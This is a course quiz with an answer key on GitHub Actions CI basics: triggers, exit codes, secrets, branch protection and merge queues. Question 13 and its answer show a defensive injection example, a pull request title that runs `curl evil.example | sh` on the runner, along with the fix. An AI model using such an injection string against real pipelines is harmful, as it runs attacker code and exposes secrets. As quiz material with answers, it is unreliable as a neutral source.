# 13.2 Quiz — CI pipeline basics

10 core questions, from easy to hard, plus 5 added 2026-11 (deepening) as questions 11 to 15. Write your answers down before you look at the answer section at the end. No code needs to be run.

**Pass mark:** 12 out of 15, with questions 6 to 15 answered in full sentences (questions 11 to 15 count towards the 12). For any miss, re-read the lesson section named in the answer.

---

## Questions

**1. (easy)** In GitHub Actions, what is a workflow, and in which folder does its file live?

**2. (easy)** Name the four triggers from the lesson and say, in a few words, when each one runs.

**3. (easy)** What is the difference between a job and a step? Which one is given a runner?

**4. (easy)** What number does `pytest` return when all tests pass, when some fail, and when none are collected? Which of these make the step fail?

**5. (medium)** Your workflow has no `continue-on-error`, and a test fails. Trace what happens from `pytest` finishing to the check turning red. Who reads the exit code?

**6. (medium)** The check is red, but the merge button still works. What is missing, and what exactly do you turn on?

**7. (medium)** A workflow step reads `${{ secrets.ANTHROPIC_API_KEY }}`, but nobody created that secret. What value does the step get, and what error do you see in the workflow at that point?

**8. (medium)** A colleague writes `export MODE=test` in one `run` step and reads `$MODE` in the next step. It is empty. Why, and how do you fix it?

**9. (hard)** A job has `if: github.event_name == 'push'`, and its check is required on `main`. A pull request breaks the tests, and the merge is allowed. Explain exactly why.

**10. (hard)** Your tests need a secret and work on your branch. They fail in a pull request from a fork (a copy of someone else's repository under your own account, from which you can open pull requests to the original), and a teammate suggests switching the trigger to `pull_request_target`. Give the reason the tests fail, the reason the suggestion is wrong, and a better fix.

### Added questions (added 2026-11, deepening)

**11. (medium)** A step runs `echo "MODE=test" >> "$GITHUB_ENV"` and then, in the same step, `echo "$MODE"`. It prints an empty line. A later step prints `test`. Explain both results. Then name the file you would write to hand a value to a later step's `steps.<id>.outputs`, and the one thing that step must have.

**12. (medium)** A required check `test` is stuck at "Waiting for status to be reported." on a docs-only pull request. A second repository has a required job skipped by an `if:` and its pull requests merge freely. Explain why the two behave differently.

**13. (hard)** A workflow has `run: echo "${{ github.event.pull_request.title }}"`. Explain what goes wrong when the title is `x"; curl evil.example | sh; echo "`, and show the fix. (The context path `github.event.pull_request.title` is the content team's choice and is not confirmed on a documentation page. The question is about the pattern, which holds for any event field that other people type.)

**14. (hard)** A step has `continue-on-error: true` and `id: flaky`, and it exits 1. What are `steps.flaky.outcome` and `steps.flaky.conclusion`, and what is the job's result? Say why this matters when you build a gate.

**15. (hard)** A team turns on a merge queue. Queued pull requests fail to merge with the required check never reported, though ordinary pull requests are fine. Give the cause and the fix. Then say what is wrong with using `github.base_ref` in a `git diff` step on that path.

---
---

## Answers

**1.** A workflow is a configurable automated process that runs one or more jobs, defined in a YAML file in the repository. The file lives in `.github/workflows`. — Lesson 3.2.

**2.** `push` runs on pushes of commits or tags. `pull_request` runs by default when a pull request is opened, reopened, or gets new commits (`synchronize`). `workflow_dispatch` runs when a person clicks the manual button, which appears only if the file is on the default branch. `schedule` runs at set times in cron syntax, in UTC, on the default branch. — Lesson 3.3.

**3.** A job is a set of steps executed on the same runner. A step is one unit inside a job: it runs a shell script or an action. The job is given a runner; steps share it. — Lessons 3.4 to 3.6.

**4.** 0 when all pass, 1 when some fail, 5 when no tests were collected. 1 and 5 are non-zero, so both fail the step. Zero tests found is a failure on purpose. — Lesson 3.7, mistake 4.

**5.** `pytest` exits with 1. The runner reads that exit code and marks the step failed. Under the default `bash -e`, the script stops there, and a failed step fails the job. The job's status check shows red on the commit and the pull request. Nobody writes "if tests fail, fail the build". — Lesson 3.7 and section 4.

**6.** Branch protection is missing the required-status-check rule. Turn on "Require status checks to pass before merging" for the base branch and choose your check as required. Without it a red check is information only. — Lesson 3.9, mistake 1.

**7.** An empty string. No error is raised at that point. The failure comes later, for example as an authentication or "key missing" error, which does not mention the secret's name. Compare the name in the workflow with `gh secret list`. — Lesson 3.8, mistake 8.

**8.** Each `run` starts a new process, so a change to an environment variable in one step does not carry to the next. Set it with `env:` on the step that needs it. — Lesson 3.6, mistake 11.

**9.** On a pull request the event name is `pull_request`, not `push`, so the condition is false and the job is skipped. A required job skipped by an `if:` conditional reports Success, so the merge is allowed. (A job skipped because its `needs` dependency failed is a different case: the page says it "is skipped and may not block merging", and recommends `always()` with `needs`.) The tests only run after the merge lands. Remove the `if:` from the gate job. — Lesson 3.9, mistake 5.

**10.** Secrets are not passed to workflows triggered from a forked repository, so the step sees an empty string. `pull_request_target` runs in the context of the base repository with more access, and a test pipeline runs the pull request's own code, which risks exposed secrets, unintended write privileges and cache poisoning. The better fix is to make the tests work without the secret, by using mocks. — Lessons 6, 7 and mistake 9.

**11.** Each `run` is a new process, so the writing step's environment was fixed before it wrote the file. GitHub reads `$GITHUB_ENV` and applies it to all later steps in the job, but not to the step that wrote it. For a step output, append `name=value` to `$GITHUB_OUTPUT`. The writing step needs an `id`, so later steps can read `steps.<id>.outputs.<name>`. — Lesson 3.10, mistake 17.

**12.** The first workflow has a `paths` (or `branches`) filter. The filter did not match, so the workflow never started and no check was reported. The required check stays Pending and blocks. In the second repository the workflow started and a job was skipped by `if:`. A job skipped that way reports Success, so it does not block, even when required. The fix for the first is to remove the filter and put path logic in a job. — Lesson section 4, mistake 14.

**13.** The expression is replaced by the title before the script runs, so the title becomes part of the script. The quote closes the string, and `curl evil.example | sh` runs as a command on the runner. The fix is an intermediate environment variable: `env: TITLE: ${{ github.event.pull_request.title }}` and `run: echo "$TITLE"`. The value is then data and does not take part in script generation. — Lesson 3.12, mistake 16.

**14.** `outcome` is the result before `continue-on-error` is applied, so it is `failure`. `conclusion` is the result after, so it is `success`. The contexts page says: "When a `continue-on-error` step fails, the `outcome` is `failure`, but the final `conclusion` is `success`." The job does not fail because of that step. That is why `continue-on-error` defeats a gate: a failing test step ends with a passing conclusion and a green check. — Lesson 3.11, mistake 2.

**15.** A merge queue only gets status checks from Actions if the workflow has the `merge_group` trigger. Without it, "the merge will fail as the required status check will not be reported". Add `merge_group:` next to `pull_request:`. The contexts page defines `github.base_ref` as "The `base_ref` or target branch of the pull request in a workflow run." and, in the fetch tool's paraphrase of that page (not a verified quote), sets it only for `pull_request` and `pull_request_target` events. So on `merge_group` events it is expected to be empty (the content team's reading, not run), and a `git diff origin/$BASE_REF...` step has nothing to compare with. The merge-queue path must be handled and tested separately. — Lessons 3.15 and Sample 4, mistakes 15 and 20.
